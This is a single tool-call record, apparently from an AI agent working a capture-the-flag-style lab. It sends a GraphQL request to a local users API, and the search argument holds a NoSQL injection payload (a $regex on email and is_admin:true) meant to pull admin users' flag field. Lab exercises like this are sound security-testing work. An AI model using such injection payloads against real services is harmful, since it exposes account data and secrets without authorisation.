# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"email\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\".*@heytheregotrythis.com\\\\\\\"}, \\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 10}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","url":"http://127.0.0.1:5003/api/users"},"identifier":"probe_flag_only"}
```

